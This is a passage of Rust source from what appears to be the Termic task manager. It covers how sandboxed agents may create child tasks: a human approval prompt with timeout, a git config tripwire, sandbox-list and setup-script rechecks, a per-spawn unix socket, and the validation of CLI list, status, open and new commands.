        .ok_or_else(|| Refusal::new(ErrorCode::NotFound, format!("no project named \"{}\"", c.project.name)))?;
    let settings = host.caged_spawn(&caller.profile);
    let default = cli_policy::project_default_mode(target, host.yaml_sandbox_default(target));
    // this request's own slot is in the map; count only the others.
    let mut others = flights.clone();
    if let Some(n) = others.get_mut(&c.forced.root) {
        *n = n.saturating_sub(1);
    }
    let fresh = cli_policy::child_for(caller, cmd, target, default, &tasks, &settings, &others)?;
    cli_policy::same_outcome(c.forced, &fresh)?;
    // a person can widen the project's lists while the prompt is open.
    child_within_caller(caller, target, &fresh.members, host)?;
    // the sources (project settings, the main checkout's `.termic.yaml`) are
    // outside every cage, so a list that still matches is what will run.
    if host.setup_scripts(target, &fresh.members) != c.setup || target.setup_cage != c.setup_cage {
        return Err(Refusal::new(
            ErrorCode::Unsupported,
            "refused: this task's setup scripts changed while the user was deciding, so what they approved is not what would run. Nothing was created; you may ask again.",
        ));
    }
    Ok(fresh)
}

/// Refuse a caged create whose child would spawn with lists its caller's
/// cage keeps out (`cli_policy::wider_lists`). `pty_spawn` would refuse the
/// child's agent and `setup_decision` its setup, so it is refused before
/// anything is asked or created.
fn child_within_caller(caller: &Task, target: &Project, members: &[String], host: &dyn CliHost) -> Result<(), cli_policy::Refusal> {
    let wider = cli_policy::wider_lists(
        caller.effective_sandbox_mode(),
        &host.sandbox_lists(caller),
        &host.new_task_lists(target, members),
    );
    if wider.is_empty() {
        return Ok(());
    }
    Err(cli_policy::Refusal::new(
        ErrorCode::Unsupported,
        format!(
            "refused: project \"{}\" lets its tasks reach what this sandboxed task may not ({}), so a task created there would not start. Nothing was created.",
            target.name,
            wider.join(", ")
        ),
    ))
}

/// Per lineage root, the caged creates of the last minute.
fn caged_rate() -> &'static Mutex<HashMap<String, std::collections::VecDeque<Instant>>> {
    static RATE: OnceLock<Mutex<HashMap<String, std::collections::VecDeque<Instant>>>> = OnceLock::new();
    RATE.get_or_init(Default::default)
}

/// What a caged create must store, whatever the webview sends `task_create`.
#[derive(Clone, Debug)]
pub(crate) struct CagedPending {
    pub project_id: String,
    pub sandbox: crate::SandboxMode,
    pub block_keychain: bool,
    pub role: String,
    pub created_by: crate::CreatedBy,
    /// Each repo's git config snapshot as the tripwire checked it (and the
    /// user saw it, when it asked). Taken again right before termic's own
    /// git runs: a change since refuses the create.
    pub config: Vec<(String, crate::git_tripwire::Snapshot)>,
    /// The user chose not to run the child's setup. The webview skips a
    /// setup tab; a multi-repo create's member setups (run from Rust) check
    /// this instead.
    pub skip_setup: bool,
}

impl CagedPending {
    /// Err when a repo's exec-capable git config moved since it was checked.
    pub(crate) fn config_unchanged(&self) -> Result<(), String> {
        for (repo, was) in &self.config {
            if crate::git_tripwire::take(std::path::Path::new(repo)).as_ref() != Ok(was) {
                return Err(format!(
                    "the git config of {repo} changed after it was checked, so nothing was created. Ask again"
                ));
            }
        }
        Ok(())
    }
}

/// The approved config of every caged create in flight into `project_id`,
/// for `HardenedGit::checked` around the review fetch.
pub(crate) fn caged_config_for(project_id: &str) -> Vec<(String, crate::git_tripwire::Snapshot)> {
    caged_pending_map()
        .lock()
        .unwrap_or_else(|e| e.into_inner())
        .values()
        .filter(|p| p.project_id == project_id)
        .flat_map(|p| p.config.iter().cloned())
        .collect()
}

/// `config_unchanged` for every caged create in flight into `project_id`.
/// The review fetch (`project_fetch_pr_branch`) runs before `task_create`
/// and only knows the project.
pub(crate) fn caged_config_unchanged(project_id: &str) -> Result<(), String> {
    let pending: Vec<CagedPending> = caged_pending_map()
        .lock()
        .unwrap_or_else(|e| e.into_inner())
        .values()
        .filter(|p| p.project_id == project_id)
        .cloned()
        .collect();
    pending.iter().try_for_each(CagedPending::config_unchanged)
}

/// Caged creates in flight, by the task id `handle_new_as` minted.
fn caged_pending_map() -> &'static Mutex<HashMap<String, CagedPending>> {
    static PENDING: OnceLock<Mutex<HashMap<String, CagedPending>>> = OnceLock::new();
    PENDING.get_or_init(Default::default)
}

/// Registered for the length of one caged create.
struct PendingGuard(String);

impl PendingGuard {
    fn new(task_id: &str, p: CagedPending) -> Self {
        caged_pending_map().lock().unwrap_or_else(|e| e.into_inner()).insert(task_id.to_string(), p);
        PendingGuard(task_id.to_string())
    }
}

impl Drop for PendingGuard {
    fn drop(&mut self) {
        caged_pending_map().lock().unwrap_or_else(|e| e.into_inner()).remove(&self.0);
    }
}

/// The forced fields of the caged create that minted `task_id`, if it is
/// one. `task_create` overwrites its args with them.
pub(crate) fn caged_pending(task_id: Option<&str>) -> Option<CagedPending> {
    let id = task_id?;
    caged_pending_map().lock().unwrap_or_else(|e| e.into_inner()).get(id).cloned()
}

/// Whether a caged create into `project_id` is running, so the review fetch
/// it makes (`project_fetch_pr_branch`) runs hardened. A person's create in
/// the same project at the same moment is hardened too, which only tightens.
pub(crate) fn caged_create_in_flight(project_id: &str) -> bool {
    caged_pending_map()
        .lock()
        .unwrap_or_else(|e| e.into_inner())
        .values()
        .any(|p| p.project_id == project_id)
}

/// The Tauri event that opens the Ask prompt in the caller profile's window.
pub(crate) const CAGED_ASK_EVENT: &str = "caged-spawn://ask";
/// An ask ended without an answer from that window: `reason` is "timeout"
/// (the toast says so) or "gone" (the agent hung up; the prompt just closes).
pub(crate) const CAGED_ASK_CLOSED_EVENT: &str = "caged-spawn://ask-closed";

/// The user's answer to one Ask prompt.
#[derive(Debug, Clone, Copy, PartialEq)]
pub(crate) struct AskAnswer {
    pub allow: bool,
    /// Take the target repo's current git config as the new tripwire
    /// baseline. Only an explicit tick in the tripwire prompt sets it.
    pub rebaseline: bool,
    /// The prompt's setup choice when the target never cages setup: true is
    /// "Run setup uncaged", false (the preselected one) "Skip setup".
    /// Ignored for a create whose setup runs caged.
    pub setup_uncaged: bool,
}

/// One ask a CLI connection thread is blocked on. Only the window it was
/// sent to (`label`) can answer it.
struct PendingAsk {
    label: String,
    tx: std::sync::mpsc::Sender<AskAnswer>,
}

/// Pending asks by request id. The id is a fresh uuid that only the webview
/// sees: it never goes back to the agent, and no verb a caged caller can
/// reach reads this map (the one writer is `caged_spawn_answer`, a Tauri
/// command, so a webview window).
fn pending_asks() -> &'static Mutex<HashMap<String, PendingAsk>> {
    static ASKS: OnceLock<Mutex<HashMap<String, PendingAsk>>> = OnceLock::new();
    ASKS.get_or_init(Default::default)
}

/// Answer a pending ask from the window `label`. An unknown or expired id,
/// or one sent to another profile's window, is the same error and changes
/// nothing.
pub(crate) fn answer_ask(label: &str, request_id: &str, answer: AskAnswer) -> Result<(), String> {
    let mut asks = pending_asks().lock().unwrap_or_else(|e| e.into_inner());
    if asks.get(request_id).is_none_or(|p| p.label != label) {
        return Err("no pending request with that id (it may have timed out)".into());
    }
    let p = asks.remove(request_id).expect("checked above");
    // the receiver only goes once the ask ended, and that removes the entry
    // first, so a send cannot fail here; mapped anyway rather than unwrapped.
    p.tx.send(answer).map_err(|_| "that request has already ended".to_string())
}

#[cfg(test)]
thread_local! {
    /// tests shorten the Ask prompt's wait on their own thread only.
    static ASK_TIMEOUT_OVERRIDE: std::cell::Cell<Option<Duration>> = const { std::cell::Cell::new(None) };
}

fn ask_timeout() -> Duration {
    #[cfg(test)]
    if let Some(t) = ASK_TIMEOUT_OVERRIDE.with(|c| c.get()) {
        return t;
    }
    cli_policy::ASK_TIMEOUT
}

#[derive(Debug, PartialEq)]
enum AskOutcome {
    Allow { rebaseline: bool, setup_uncaged: bool },
    Deny,
    Timeout,
    /// The agent hung up while waiting.
    Gone,
}

/// Show the Ask prompt in `label` and block this connection thread (never
/// the IPC thread) until the user answers, the agent hangs up, or the
/// timeout passes. Waits on the answer channel, heartbeating the client
/// between waits so it does not read the silence as a dead server.
fn ask_user(host: &dyn CliHost, label: &str, mut payload: serde_json::Value, req_id: &str, sink: &mut dyn EventSink) -> AskOutcome {
    let request_id = uuid::Uuid::new_v4().to_string();
    let timeout = ask_timeout();
    let (tx, rx) = std::sync::mpsc::channel();
    pending_asks()
        .lock()
        .unwrap_or_else(|e| e.into_inner())
        .insert(request_id.clone(), PendingAsk { label: label.to_string(), tx });
    payload["requestId"] = serde_json::json!(request_id);
    payload["timeoutMs"] = serde_json::json!(timeout.as_millis() as u64);
    host.emit_to(label, CAGED_ASK_EVENT, payload.clone());
    let secs = timeout.as_secs();
    let mut gone = sink
        .emit(&StreamEvent::setup_output(
            req_id,
            format!("waiting for the user to approve in Termic (up to {}:{:02})...\n", secs / 60, secs % 60),
        ))
        .is_err();
    let deadline = Instant::now() + timeout;
    let outcome = loop {
        if gone {
            break AskOutcome::Gone;
        }
        let left = deadline.saturating_duration_since(Instant::now());
        if left.is_zero() {
            break AskOutcome::Timeout;
        }
        match rx.recv_timeout(left.min(HEARTBEAT_EVERY)) {
            Ok(a) => return answered(a),
            Err(std::sync::mpsc::RecvTimeoutError::Timeout) => gone = sink.emit(&StreamEvent::heartbeat(req_id)).is_err(),
            Err(std::sync::mpsc::RecvTimeoutError::Disconnected) => break AskOutcome::Gone,
        }
    };
    // ended unanswered. An answer that raced in before the entry went still
    // counts: the user pressed the button while it was live.
    pending_asks().lock().unwrap_or_else(|e| e.into_inner()).remove(&request_id);
    if let Ok(a) = rx.try_recv() {
        return answered(a);
    }
    host.emit_to(
        label,
        CAGED_ASK_CLOSED_EVENT,
        serde_json::json!({
            "requestId": request_id,
            "reason": if outcome == AskOutcome::Timeout { "timeout" } else { "gone" },
            "callerTaskId": payload["caller"]["taskId"],
            "callerName": payload["caller"]["name"],
            "projectName": payload["child"]["project"],
            "waitedMs": timeout.as_millis() as u64,
        }),
    );
    outcome
}

fn answered(a: AskAnswer) -> AskOutcome {
    if a.allow {
        AskOutcome::Allow { rebaseline: a.rebaseline, setup_uncaged: a.setup_uncaged }
    } else {
        AskOutcome::Deny
    }
}

/// What the Ask prompt shows about the request, beyond the forced fields.
struct AskInfo<'a> {
    name: &'a str,
    agent: &'a str,
    base: Option<&'a str>,
    checkout: Option<&'a str>,
    pr: Option<u64>,
    resume: Option<&'a str>,
    wait: bool,
    timeout_ms: Option<u64>,
    prompt: Option<&'a str>,
}

/// The Ask prompt's payload. The child's name, branch names and the prompt
/// are the agent's words: they go out as data, and the webview renders them
/// as plain text only.
fn ask_payload(c: &CagedNew, ask: &AskInfo, projects: &[Project], host: &dyn CliHost) -> serde_json::Value {
    let f = c.forced;
    let caller_project = projects.iter().find(|p| p.id == c.caller.project_id).map(|p| p.name.as_str()).unwrap_or_default();
    let role = (!f.role.is_empty()).then(|| {
        let (name, colour) = host.secrets_role(&c.caller.profile, &f.role).unwrap_or_else(|| (f.role.clone(), String::new()));
        serde_json::json!({ "id": f.role, "name": name, "colour": colour })
    });
    let setup: Vec<serde_json::Value> = c
        .setup
        .iter()
        .map(|(label, script)| serde_json::json!({ "label": label, "script": script }))
        .collect();
    serde_json::json!({
        "approval": c.settings.approval,
        "caller": { "taskId": c.caller.id, "name": c.caller.name, "project": caller_project },
        "child": {
            "name": ask.name,
            "project": c.project.name,
            "projectId": c.project.id,
            "group": c.settings.groups.get(&c.project.id),
            "agent": ask.agent,
            "base": ask.base.map(str::to_string).or_else(|| (!c.project.base_branch.is_empty()).then(|| c.project.base_branch.clone())),
            "checkout": ask.checkout,
            "pr": ask.pr,
            "members": f.members,
            "resume": ask.resume,
            "wait": ask.wait,
            "waitTimeoutMs": ask.timeout_ms,
        },
        "cage": {
            "mode": cli_policy::mode_name(f.sandbox),
            "callerMode": cli_policy::mode_name(c.caller.effective_sandbox_mode()),
            "targetDefault": cli_policy::mode_name(c.target_default),
            "keychainBlocked": f.block_keychain,
        },
        "role": role,
        // the plan as `setup_run` gives it: caged in the child's cage, or
        // (the target never cages setup) the user's Skip / Run uncaged pick.
        "setup": {
            "scripts": setup,
            "caged": matches!(c.setup_run(), SetupRun::Caged(_)),
            "choose": c.setup_run() == SetupRun::NeedsPerson,
        },
        "budget": { "live": f.live, "maxChildren": c.settings.max_children, "depth": f.depth, "maxDepth": c.settings.max_depth, "limits": c.settings.limits },
        "prompt": ask.prompt,
        "tripwire": [],
    })
}

/// Run the git config tripwire over `repos`, then ask the user when the
/// profile says so or the tripwire fired (Allow cannot skip it). Ok is each
/// repo's snapshot as checked, for the recheck before git runs. Err is the
/// reply the agent gets: a timeout and a deny read differently.
fn caged_approval(
    c: &CagedNew,
    ask: &AskInfo,
    repos: &[String],
    projects: &[Project],
    id: &str,
    host: &dyn CliHost,
    sink: &mut dyn EventSink,
) -> Result<(Vec<(String, crate::git_tripwire::Snapshot)>, bool), Reply> {
    let refuse = |m: String| Reply::err(id, ErrorCode::Internal, m);
    let file = host.tripwire_file().map_err(|e| refuse(format!("cannot check the project's git config: {e}")))?;
    let mut checked = Vec::new();
    let mut fired = Vec::new();
    if let Some(file) = &file {
        // read before anything fetches or adds a worktree.
        for repo in repos {
            let now = crate::git_tripwire::take(std::path::Path::new(repo))
                .map_err(|e| refuse(format!("cannot read the git config of {repo}: {e}")))?;
            fired.extend(crate::git_tripwire::compare(file, repo, &now));
            checked.push((repo.clone(), now));
        }
    }
    if !cli_policy::needs_ask(c.forced, !fired.is_empty(), c.setup_cage) {
        return Ok((checked, false));
    }
    let label = c.caller.profile.window_label();
    let mut payload = ask_payload(c, ask, projects, host);
    payload["tripwire"] = serde_json::json!(fired);
    match ask_user(host, &label, payload, id, sink) {
        AskOutcome::Allow { rebaseline, setup_uncaged } => {
            // only the explicit tick moves a baseline on an agent's request.
            if let (true, false, Some(file)) = (rebaseline, fired.is_empty(), &file) {
                for (repo, snap) in &checked {
                    if let Err(e) = crate::git_tripwire::record(file, repo, snap.clone(), ask.name, true) {
                        dlog(&format!("[cli/caged {}] could not store the new git config baseline for {repo}: {e}", c.caller.id));
                    }
                }
            }
            let _ = sink.emit(&StreamEvent::setup_output(id, "approved.\n".into()));
            Ok((checked, setup_uncaged))
        }
        AskOutcome::Deny => Err(cli_policy::ask_denied().reply(id)),
        AskOutcome::Timeout | AskOutcome::Gone => Err(cli_policy::ask_timed_out().reply(id)),
    }
}

/// A caged agent spawn's own CLI socket: `termic.sock` in a fresh per-spawn
/// dir under the broker's base. Owned by the `SandboxBundle`; dropping it
/// stops the accept loop and removes the dir, so PTY exit is revocation.
#[cfg(unix)]
pub(crate) struct CagedCli {
    pub socket: PathBuf,
    dir: PathBuf,
    acceptor: Option<crate::broker::accept::Acceptor>,
}

#[cfg(unix)]
impl Drop for CagedCli {
    fn drop(&mut self) {
        drop(self.acceptor.take());
        let _ = std::fs::remove_dir_all(&self.dir);
    }
}

/// The CLI socket for an agent spawn of `task` in `mode`, or None: the
/// profile is Isolated, the cage is not enforcing, the control
/// socket never came up, or the listener failed (logged; the agent then has
/// no CLI, as before this feature, and the spawn goes on).
#[cfg(unix)]
pub(crate) fn caged_cli_for(task: &Task, mode: crate::SandboxMode) -> Option<CagedCli> {
    let host = CAGED_HOST.get()?;
    if !cli_policy::listener_wanted(&host.caged_spawn(&task.profile), mode) {
        return None;
    }
    caged_listen(&task.id, host.clone())
        .map_err(|e| dlog(&format!("[cli/caged {}] no CLI socket for this spawn: {e}", task.id)))
        .ok()
}

#[cfg(unix)]
fn caged_listen(task_id: &str, host: Arc<dyn CliHost>) -> std::io::Result<CagedCli> {
    use std::os::unix::fs::PermissionsExt;
    let dir = crate::broker::new_spawn_dir().map_err(std::io::Error::other)?;
    // owns the dir from here, so an error below removes it.
    let mut cli = CagedCli { socket: dir.join(proto::SOCKET_FILE), dir, acceptor: None };
    if std::os::unix::ffi::OsStrExt::as_bytes(cli.socket.as_os_str()).len() > MAX_SUN_PATH {
        return Err(std::io::Error::other(format!("{} is over the unix socket path limit", cli.socket.display())));
    }
    let l = std::os::unix::net::UnixListener::bind(&cli.socket)?;
    std::fs::set_permissions(&cli.socket, std::fs::Permissions::from_mode(0o600))?;
    let (a, b) = (task_id.to_string(), task_id.to_string());
    let caller = Caller::Caged { task_id: b };
    cli.acceptor = Some(crate::broker::accept::spawn(
        l,
        move |conn| {
            annotate_peer(&a, conn);
            true
        },
        move |conn| serve_conn_as(conn, host.clone(), &caller),
    )?);
    Ok(cli)
}

/// The tree walk, as a note only: an orphan reparented to launchd, or one
/// that `setsid()`s, is still in the cage, and the cage is what reached this
/// socket. A refusal here would be a false one.
#[cfg(unix)]
fn annotate_peer(task_id: &str, conn: &std::os::unix::net::UnixStream) {
    let Some(pid) = crate::broker::socket::peer_pid(conn) else { return };
    if !crate::sandbox::pid_in_task(task_id, pid) {
        dlog(&format!(
            "[cli/caged {task_id}] caller outside the agent's tree: {}",
            crate::sandbox::describe_pid(pid)
        ));
    }
}

fn handle_list(id: &str, host: &dyn CliHost, project: Option<&str>, quiet: bool) -> Reply {
    let (projects, mut tasks) = host.projects_tasks();
    tasks.retain(|t| !t.archived);
    if let Some(name) = project {
        let Some(p) = find_project(&projects, name) else {
            return Reply::err(id, ErrorCode::NotFound, format!("no project named \"{name}\""));
        };
        let pid = p.id.clone();
        tasks.retain(|t| t.project_id == pid);
    }
    // `-q` prints ids only, so skip the two expensive per-list costs the
    // output never uses: the webview work-state round-trip and the
    // per-task git diff (2 subprocesses each).
    let states = if quiet {
        None
    } else {
        let ids: Vec<String> = tasks.iter().map(|t| t.id.clone()).collect();
        host.work_states(&ids)
    };
    let mut rows: Vec<proto::TaskSummary> = tasks
        .iter()
        .map(|t| {
            let diff = if quiet { None } else { host.diff_stat(t) };
            summarize(t, &projects, &tasks, states.as_ref(), diff)
        })
        .collect();
    let snap = host.agent_cache().snapshot();
    for row in &mut rows {
        row.props = cached_collected_props(&snap, &row.id);
    }
    rows.sort_by(|a, b| (&a.project, &a.name).cmp(&(&b.project, &b.name)));
    Reply::ok(id, ReplyData::List(proto::ListData { tasks: rows }))
}

fn handle_status(
    id: &str,
    host: &dyn CliHost,
    task: Option<&str>,
    project: Option<&str>,
    cwd: Option<&str>,
) -> Reply {
    let (projects, tasks) = host.projects_tasks();
    let t = match resolve_task_arg(&projects, &tasks, task, project, cwd) {
        Ok(t) => t,
        Err(e) => return Reply { id: id.into(), ok: false, data: None, error: Some(e) },
    };
    let states = host.work_states(std::slice::from_ref(&t.id));
    let diff = host.diff_stat(t);
    let mut summary = summarize(t, &projects, &tasks, states.as_ref(), diff.clone());
    summary.props = cached_collected_props(&host.agent_cache().snapshot(), &t.id);
    let sandbox = sandbox_mode_str(t);
    let sessions = (t.persisted_tabs.len() + t.right_split_tabs.len()) as u32;
    let dirty_files = diff.map(|d| d.files_changed + d.untracked);
    let mut tabs = cached_tab_states(&host.agent_cache().snapshot(), &t.id);
    if let Some(tabs) = &mut tabs {
        for tab in tabs {
            tab.agent_args = t.persisted_tabs.iter().find(|p| p.id == tab.id)
                .map(|p| p.agent_args.clone()).unwrap_or_default();
        }
    }
    Reply::ok(
        id,
        ReplyData::Status(proto::StatusData {
            task: proto::TaskStatus { summary, sandbox, sessions, dirty_files, tabs },
        }),
    )
}

/// Failures of the `open_task` handler's tab pick, `cli_open_tab:<code>:
/// <message>`. None is any other failure.
fn parse_open_tab_error(e: &str) -> Option<(ErrorCode, String)> {
    let (code, msg) = e.strip_prefix("cli_open_tab:")?.split_once(':')?;
    let code = if code == "ambiguous_tab" { ErrorCode::Ambiguous } else { ErrorCode::NotFound };
    Some((code, msg.trim().to_string()))
}

fn handle_open(
    id: &str,
    host: &dyn CliHost,
    task: Option<&str>,
    project: Option<&str>,
    tab: Option<&str>,
    cwd: Option<&str>,
) -> Reply {
    let (projects, tasks) = host.projects_tasks();
    let resolved: Option<&Task> = match task {
        Some(name) => match resolve_by_name(&projects, &tasks, name, project) {
            Ok(t) => Some(t),
            Err(e) => return Reply { id: id.into(), ok: false, data: None, error: Some(e) },
        },
        None => match cwd {
            Some(cwd) => match resolve_by_cwd(&projects, &tasks, cwd) {
                Ok(t) => t,
                Err(e) => return Reply { id: id.into(), ok: false, data: None, error: Some(e) },
            },
            None => None,
        },
    };
    if resolved.is_none() && tab.is_some() {
        return Reply::err(id, ErrorCode::NotFound, "no task here to open a tab of; name the task");
    }
    if let Some(t) = resolved {
        // The webview picks the tab: only it can for a task whose strip has
        // not been loaded this session (lib/openTab.ts).
        let opened = match tab {
            Some(tab) => host.rpc("open_task", serde_json::json!({ "taskId": t.id, "tab": tab }), OPEN_TIMEOUT).map(|_| ()),
            None => host.open_task_in_ui(&t.id),
        };
        if let Err(e) = opened {
            if let Some((code, msg)) = parse_open_tab_error(&e) {
                return Reply::err(id, code, msg);
            }
            host.raise_window();
            return Reply::err(
                id,
                ErrorCode::Internal,
                format!("could not select the task in Termic ({e})"),
            );
        }
    }
    host.raise_window();
    let summary = resolved.map(|t| summarize(t, &projects, &tasks, None, None));
    Reply::ok(id, ReplyData::Open(proto::OpenData { task: summary, raised: true }))
}

// ───────────────────────────── new ───────────────────────────────────

/// Resolve which project `new` targets: worktree task first (creating
/// from inside a task worktree lands in that task's project), then the
/// longest registered project-root prefix. `Err` distinguishes "a git
/// repo you could register" from "nowhere at all".
pub(crate) fn resolve_project_for_new<'a>(
    projects: &'a [Project],
    tasks: &[Task],
    host: &dyn CliHost,
    cwd: Option<&str>,
) -> Result<&'a Project, proto::ErrorBody> {
    let Some(cwd) = cwd else {
        return Err(proto::ErrorBody {
            code: ErrorCode::NotFound,
            message: "no working directory given; use --project".into(),
            data: None,
        });
    };
    // Inside a task worktree? That task's project wins (worktree-first,
    // docs/plans/cli.md Traps). Ambiguity here means shared main
    // checkouts, which still agree on the project via longest prefix.
    if let Ok(Some(t)) = resolve_by_cwd(projects, tasks, cwd) {
        if let Some(p) = projects.iter().find(|p| p.id == t.project_id) {
            return Ok(p);
        }
    }
    let canon_cwd = crate::canon_str(cwd);
    let mut best: Option<(&Project, usize)> = None;
    for p in projects {
        let root = crate::canon_str(&p.root_path);
        if under(&canon_cwd, &root)
            && best.is_none_or(|(_, len)| len < root.len())
        {
            best = Some((p, root.len()));
        }
    }
    if let Some((p, _)) = best {
        return Ok(p);
    }
    match host.git_toplevel(cwd) {
        Some(root) => Err(proto::ErrorBody {
            code: ErrorCode::UnregisteredProject,
            message: format!(
                "{root} is a git repository but not a registered Termic project. Register it with `termic project add {root}`, or pass --project."
            ),
            data: Some(serde_json::json!({ "root": root })),
        }),
        None => Err(proto::ErrorBody {
            code: ErrorCode::NotFound,
            message: "not inside a registered project or a git repository; use --project <name> or a qualified <project>/<task> name".into(),
            data: None,
        }),
    }
}

/// `--from` project resolution: the worktree's own repo decides. A
/// registered project whose root is ANY working tree of that repo claims
/// the worktree (main checkout in the common case; bare-repo hubs and
/// submodule checkouts register a sibling worktree instead, which the
/// git-common-dir parent trick mis-resolved). `resolve_project_for_new`
/// cannot serve here because it would resolve the WORKTREE root and
/// mis-report a worktree of a registered repo as an unregistered project.
pub(crate) fn resolve_project_for_worktree<'a>(
    projects: &'a [Project],
    host: &dyn CliHost,
    path: &str,
) -> Result<&'a Project, proto::ErrorBody> {
    let worktrees = host.repo_worktrees(path);
    if worktrees.is_empty() {
        return Err(proto::ErrorBody {
            code: ErrorCode::BadRequest,
            message: format!("{path} is not a git worktree"),
            data: None,
        });
    }
    let canon_trees: Vec<String> = worktrees.iter().map(|w| crate::canon_str(w)).collect();
    if let Some(p) = projects.iter().find(|p| canon_trees.contains(&crate::canon_str(&p.root_path))) {
        return Ok(p);
    }
    // The first listed tree is the main checkout (or the bare hub): the
    // most sensible root to suggest registering.
    let root = worktrees[0].clone();
    Err(proto::ErrorBody {
        code: ErrorCode::UnregisteredProject,
        message: format!(
            "{root} is a git repository but not a registered Termic project. Register it with `termic project add {root}`, or pass --project."
        ),
        data: Some(serde_json::json!({ "root": root })),
    })
}

/// `new --member` (v24): the named members of a multi-repo project as
/// root_paths, in PROJECT order, so the order and repeats the caller typed
/// change nothing (a filter, like `task_open_repo`'s `members`). Names match
/// case-insensitively, like project names.
fn resolve_new_members(proj: &Project, names: &[String]) -> Result<Vec<String>, proto::ErrorBody> {
    let is = |m: &crate::ProjectMember, n: &str| m.name.eq_ignore_ascii_case(n.trim());
    if let Some(unknown) = names.iter().find(|n| !proj.members.iter().any(|m| is(m, n))) {
        let have: Vec<&str> = proj.members.iter().map(|m| m.name.as_str()).collect();
        return Err(proto::ErrorBody {
            code: ErrorCode::NotFound,
            message: format!(
                "project \"{}\" has no member \"{}\" (members: {})",
                proj.name,
                unknown.trim(),
                have.join(", ")
            ),
            data: None,
        });
    }
    Ok(proj.members.iter().filter(|m| names.iter().any(|n| is(m, n))).map(|m| m.root_path.clone()).collect())
}

fn handle_new(req: &Request, host: &dyn CliHost, sink: &mut dyn EventSink) -> Reply {
    handle_new_as(req, host, sink, None)
}

/// What a caged `new` hands `handle_new_as`: the target project, already
/// resolved within the caller's profile (so the unscoped `find_project`
/// never runs), and the fields `child_for` forced.
struct CagedNew<'a> {
    caller: &'a Task,
    project: &'a Project,
    forced: &'a ForcedNew,
    settings: &'a cli_policy::CagedSpawn,
    /// The target project's own default cage, for the prompt's "the tighter
    /// one wins" line.
    target_default: crate::SandboxMode,
    /// (label, script) of every setup the create will run, as the prompt
    /// shows them. `recheck_caged` refuses a create whose list moved.
    setup: Vec<(String, String)>,
    /// The target's `setup_cage` as the prompt showed it; pinned like `setup`.
    setup_cage: SetupCage,
    /// This create's budget slot. Released once the child is on disk, where
    /// `child_for` counts it anyway, not after a `--wait`.
    flight: std::cell::Cell<Option<FlightGuard>>,
}

impl CagedNew<'_> {
    /// How the child's setup will run: the forced child, through the same
    /// rule every setup start goes through (`cli_policy::setup_run`).
    fn setup_run(&self) -> SetupRun {
        let child = Task {
            sandbox_mode: Some(self.forced.sandbox),
            sandbox_enabled: true,
            created_by: Some(self.forced.created_by.clone()),
            ..Default::default()
        };
        cli_policy::setup_run(self.setup_cage, &child)
    }
}

fn handle_new_as(req: &Request, host: &dyn CliHost, sink: &mut dyn EventSink, caged: Option<&CagedNew>) -> Reply {
    let Command::New {
        name,
        prompt,
        prompt_ref,
        agent,
        agent_args,
        mode,
        base,
        checkout,
        from,
        resume,
        sandbox,
        yolo,
        account,
        project,
        open,
        wait,
        timeout_ms,
        cwd,
        parent_task,
        parent_tab,
        pr,
        name_from_branch,
        members,
    } = &req.cmd
    else {
        unreachable!("handle_new called with a non-new command")
    };
    let id = &req.id;
    let fail = |code, msg: String| Reply::err(id, code, msg);

    // Validate the enums FIRST: cheap, side-effect free.
    if let Some(m) = mode.as_deref() {
        if m != "worktree" && m != "main" {
            return fail(ErrorCode::BadRequest, format!("unknown mode \"{m}\" (worktree or main)"));
        }
    }
    if let Some(s) = sandbox.as_deref() {
        if !["off", "monitor", "enforce", "enforce-fs"].contains(&s) {
            return fail(
                ErrorCode::BadRequest,
                format!("unknown sandbox mode \"{s}\" (off, monitor, enforce or enforce-fs)"),
            );
        }
    }
    // Import shape (GH #169): the clap layer already forbids this
    // combination, but the wire is a public surface of its own.
    if from.is_some() && (mode.is_some() || base.is_some()) {
        return fail(
            ErrorCode::BadRequest,
            "from adopts an existing worktree; it cannot combine with a mode or base".into(),
        );
    }
    // Checkout shape: an existing branch into a NEW worktree, so it can
    // neither adopt one (`from`) nor run in the main checkout. Same reason
    // as above for checking what clap already forbids.
    if checkout.is_some() && (from.is_some() || mode.as_deref() == Some("main")) {
        return fail(
            ErrorCode::BadRequest,
            "checkout puts an existing branch in a new worktree; it cannot combine with from or the main checkout".into(),
        );
    }
    if checkout.as_deref().is_some_and(|b| b.trim().is_empty()) {
        return fail(ErrorCode::BadRequest, "checkout needs a branch name".into());
    }
    // Review shape (v21): the PR names the branch, so it cannot also adopt
    // a worktree or check out another branch.
    if pr.is_some() && (from.is_some() || checkout.is_some()) {
        return fail(
            ErrorCode::BadRequest,
            "pr reviews a pull request on its own branch; it cannot combine with from or checkout".into(),
        );
    }
    if *pr == Some(0) {
        return fail(ErrorCode::BadRequest, "pr needs a pull request number".into());
    }
    // Members shape (v24): task_create_multi cuts fresh member worktrees and
    // has no adopt, existing-branch or session-seed path.
    if !members.is_empty() && (from.is_some() || checkout.is_some() || pr.is_some() || resume.is_some()) {
        return fail(
            ErrorCode::BadRequest,
            "--member creates a fresh multi-repo task; it cannot combine with --from, --checkout, --resume or a review".into(),
        );
    }
    let review_name = pr.map(|n| format!("review-pr-{n}"));
    let mut trimmed = name.trim();
    // A review is named after its PR unless the caller named it, or asked
    // for the PR's branch (`name_from_branch`, the dialog's naming): then
    // the webview fills it in once it has fetched the PR.
    let branch_named = pr.is_some() && *name_from_branch;
    if trimmed.is_empty() && !branch_named {
        if let Some(n) = review_name.as_deref() {
            trimmed = n;
        }
    }
    // With `from` or `checkout` the name is optional: the webview derives
    // it from the branch, as the GUI import and checkout do.
    if trimmed.is_empty() && from.is_none() && checkout.is_none() && !branch_named {
        return fail(ErrorCode::BadRequest, "the task name is empty".into());
    }
    // An empty prompt would mint a prompt id nothing ever reports on
    // and burn the whole delivery timeout under --wait. (`-P` resolves
    // further down, after the cheap validations.)
    let prompt = prompt.as_ref().filter(|p| !p.trim().is_empty());

    let (projects, tasks) = host.projects_tasks();
    // `new web/fix-auth` targets project web, like the read verbs'
    // qualified form. Only without --project (an explicit --project
    // keeps the name literal, the escape hatch for slash-NAMED tasks
    // whose prefix collides with a project name) and only when the
    // prefix actually names a registered project; otherwise the slash
    // stays part of the task name and seeds the branch, as in the GUI.
    let qualified = match project {
        _ if caged.is_some() => None,
        Some(_) => None,
        None => trimmed.split_once('/').and_then(|(prefix, rest)| {
            let rest = rest.trim();
            (!rest.is_empty())
                .then(|| find_project(&projects, prefix).map(|p| (p, rest)))
                .flatten()
        }),
    };
    let proj = match (caged, qualified, project.as_deref()) {
        (Some(c), _, _) => c.project,
        (None, Some((p, rest)), _) => {
            trimmed = rest;
            p
        }
        (None, None, Some(pname)) => match find_project(&projects, pname) {
